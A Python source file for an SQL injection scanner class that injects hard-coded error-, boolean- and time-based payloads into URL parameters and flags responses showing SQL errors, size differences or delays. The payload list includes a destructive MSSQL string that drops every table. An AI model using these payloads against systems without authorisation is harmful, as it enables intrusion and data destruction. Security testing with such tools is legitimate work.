"""
Scripting Pro - Escáner SQL Injection
Detección de vulnerabilidades SQL Injection
"""

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from urllib.parse import urlparse, parse_qs, urlencode, urlunparse
from typing import List, Dict
import time
import re

from nucleo.escaner import BaseScanner, Finding
from nucleo.utilidades import FileManager


class SQLiScanner(BaseScanner):
    """
    Escáner de vulnerabilidades SQL Injection
    Detecta: Error-based, Boolean-based, Time-based SQLi
    """
    
    def __init__(self, config: Dict = None):
        """Initialize SQLi Scanner"""
        super().__init__(config)
        self.payloads = self._load_payloads()
    
    def _load_payloads(self) -> Dict[str, List[str]]:
        """
        Load SQL injection payloads categorized by technique
        
        Returns:
            Dictionary with payload categories
        """
        payloads = {
            'error_based': [
                # MySQL
                "'",
                "\"",
                "' OR '1'='1",
                "' OR 1=1--",
                "' OR '1'='1'--",
                "admin'--",
                "admin' #",
                "' UNION SELECT NULL--",
                "' AND 1=0 UNION SELECT NULL, NULL--",
                
                # PostgreSQL
                "';--",
                "' AND '1'='1",
                
                # MSSQL
                "'; WAITFOR DELAY '0:0:5'--",
                "' OR 1=1; EXEC sp_msforeachtable 'DROP TABLE ?'--",
                
                # Oracle
                "' OR '1'='1' AND ROWNUM=1--",
            ],
            
            'boolean_based': [
                "' AND '1'='1",
                "' AND '1'='2",
                "' OR 1=1 AND '1'='1",
                "' OR 1=2 AND '1'='2",
                " AND 1=1",
                " AND 1=2",
                "1' AND '1'='1",
                "1' AND '1'='2",
            ],
            
            'time_based': [
                # MySQL
                "' AND SLEEP(5)--",
                "1' AND SLEEP(5)#",
                "' OR IF(1=1,SLEEP(5),0)--",
                
                # PostgreSQL
                "'; SELECT pg_sleep(5)--",
                "' AND pg_sleep(5)--",
                
                # MSSQL
                "'; WAITFOR DELAY '0:0:5'--",
                "' WAITFOR DELAY '0:0:5'--",
                
                # Oracle
                "' AND DBMS_LOCK.SLEEP(5)--",
            ]
        }
        
        # Try to load additional payloads from file
        payload_file = "datos/payloads/payloads_sqli.txt"
        if os.path.exists(payload_file):
            try:
                file_payloads = FileManager.read_lines(payload_file)
                payloads['error_based'].extend(file_payloads)
            except Exception:
                pass
        
        return payloads
    
    def scan_target(self, target: str) -> List[Finding]:
        """
        Scan target URL for SQL injection vulnerabilities
        
        Args:
            target: Target URL with parameters
            
        Returns:
            List of SQLi findings
        """
        findings = []
        
        # Parse URL
        parsed_url = urlparse(target)
        params = parse_qs(parsed_url.query)
        
        if not params:
            self.logger.debug(f"No hay parámetros en {target}")
            return findings
        
        self.logger.debug(f"Probando SQLi en {target}")
        
        # Test each parameter
        for param_name in params.keys():
            # Try error-based first (fastest)
            finding = self._test_error_based(target, param_name)
            if finding:
                findings.append(finding)
                continue
            
            # Try boolean-based
            finding = self._test_boolean_based(target, param_name)
            if finding:
                findings.append(finding)
                continue
            
            # Try time-based (slowest, try last)
            finding = self._test_time_based(target, param_name)
            if finding:
                findings.append(finding)
        
        return findings
    
    def _test_error_based(self, url: str, param_name: str) -> Finding:
        """
        Test for error-based SQL injection
        
        Args:
            url: Target URL
            param_name: Parameter to test
            
        Returns:
            Finding if vulnerable, None otherwise
        """
        sql_errors = [
            # MySQL
            r"you have an error in your sql syntax",
            r"warning.*mysql_.*",
            r"unclosed quotation mark",
            r"quoted string not properly terminated",
            
            # PostgreSQL
            r"postgresql.*error",
            r"pg_query\(\)",
            r"unterminated quoted string",
            
            # MSSQL
            r"microsoft sql server",
            r"odbc sql server driver",
            r"unclosed quotation mark after",
            
            # Oracle
            r"ora-[0-9]{5}",
            r"oracle error",
            
            # Generic
            r"sql syntax",
            r"database error",
            r"syntax error",
        ]
        
        for payload in self.payloads['error_based'][:10]:  # Test first 10
            try:
                # Inject payload
                test_url = self._inject_payload(url, param_name, payload)
                response = self.http_client.get(test_url)
                
                # Check for SQL errors in response
                response_text = response.text.lower()
                for error_pattern in sql_errors:
                    if re.search(error_pattern, response_text, re.IGNORECASE):
                        finding = Finding(
                            vuln_type="SQL Injection (Error-based)",
                            url=test_url,
                            severity="critical"
                        )
                        finding.parameters = {param_name: payload}
                        finding.payload = payload
                        finding.evidence = f"Error SQL detectado en respuesta"
                        finding.description = f"SQL Injection error-based en parámetro '{param_name}'"
                        finding.remediation = "Usar prepared statements, parametrized queries, o un ORM. Validar entrada."
                        finding.cvss_score = 9.1
                        
                        return finding
                        
            except Exception as e:
                self.logger.debug(f"Error probando SQLi: {str(e)}")
        
        return None
    
    def _test_boolean_based(self, url: str, param_name: str) -> Finding:
        """
        Test for boolean-based blind SQL injection
        
        Args:
            url: Target URL
            param_name: Parameter to test
            
        Returns:
            Finding if vulnerable, None otherwise
        """
        try:
            # Get baseline response (normal query)
            baseline_response = self.http_client.get(url)
            baseline_length = len(baseline_response.text)
            
            # Test TRUE condition
            true_payload = "' AND '1'='1"
            true_url = self._inject_payload(url, param_name, true_payload)
            true_response = self.http_client.get(true_url)
            true_length = len(true_response.text)
            
            # Test FALSE condition
            false_payload = "' AND '1'='2"
            false_url = self._inject_payload(url, param_name, false_payload)
            false_response = self.http_client.get(false_url)
            false_length = len(false_response.text)
            
            # If TRUE response similar to baseline but FALSE is different, likely vulnerable
            if abs(true_length - baseline_length) < 100 and abs(false_length - baseline_length) > 100:
                finding = Finding(
                    vuln_type="SQL Injection (Boolean-based Blind)",
                    url=url,
                    severity="high"
                )
                finding.parameters = {param_name: true_payload}
                finding.payload = f"TRUE: {true_payload}, FALSE: {false_payload}"
                finding.evidence = f"Diferencia en respuestas: TRUE={true_length} bytes, FALSE={false_length} bytes"
                finding.description = f"SQL Injection boolean-based blind en parámetro '{param_name}'"
                finding.remediation = "Usar prepared statements y validación de entrada"
                finding.cvss_score = 8.2
                
                return finding
                
        except Exception as e:
            self.logger.debug(f"Error probando Boolean SQLi: {str(e)}")
        
        return None
    
    def _test_time_based(self, url: str, param_name: str) -> Finding:
        """
        Test for time-based blind SQL injection
        
        Args:
            url: Target URL
            param_name: Parameter to test
            
        Returns:
            Finding if vulnerable, None otherwise
        """
        delay_seconds = 5
        
        for payload in self.payloads['time_based'][:3]:  # Test first 3 to save time
            try:
                test_url = self._inject_payload(url, param_name, payload)
                
                # Measure response time
                start_time = time.time()
                response = self.http_client.get(test_url)
                elapsed_time = time.time() - start_time
                
                # If response took significantly longer, likely vulnerable
                if elapsed_time >= delay_seconds - 1:  # Allow 1 second tolerance
                    finding = Finding(
                        vuln_type="SQL Injection (Time-based Blind)",
                        url=test_url,
                        severity="high"
                    )
                    finding.parameters = {param_name: payload}
                    finding.payload = payload
                    finding.evidence = f"Respuesta tardó {elapsed_time:.2f} segundos"
                    finding.description = f"SQL Injection time-based blind en parámetro '{param_name}'"
                    finding.remediation = "Usar prepared statements y validación de entrada"
                    finding.cvss_score = 8.0
                    
                    return finding
                    
            except Exception as e:
                self.logger.debug(f"Error probando Time-based SQLi: {str(e)}")
        
        return None
    
    def _inject_payload(self, url: str, param_name: str, payload: str) -> str:
        """
        Inject payload into URL parameter
        
        Args:
            url: Original URL
            param_name: Parameter to inject into
            payload: SQL payload
            
        Returns:
            URL with injected payload
        """
        parsed_url = urlparse(url)
        params = parse_qs(parsed_url.query)
        params[param_name] = [payload]
        
        new_query = urlencode(params, doseq=True)
        return urlunparse((
            parsed_url.scheme,
            parsed_url.netloc,
            parsed_url.path,
            parsed_url.params,
            new_query,
            parsed_url.fragment
        ))


if __name__ == "__main__":
    # Test
    scanner = SQLiScanner({'verbose': True})
    findings = scanner.scan_target("https://example.com/user?id=1")
    print(f"Encontradas {len(findings)} vulnerabilidades SQLi")
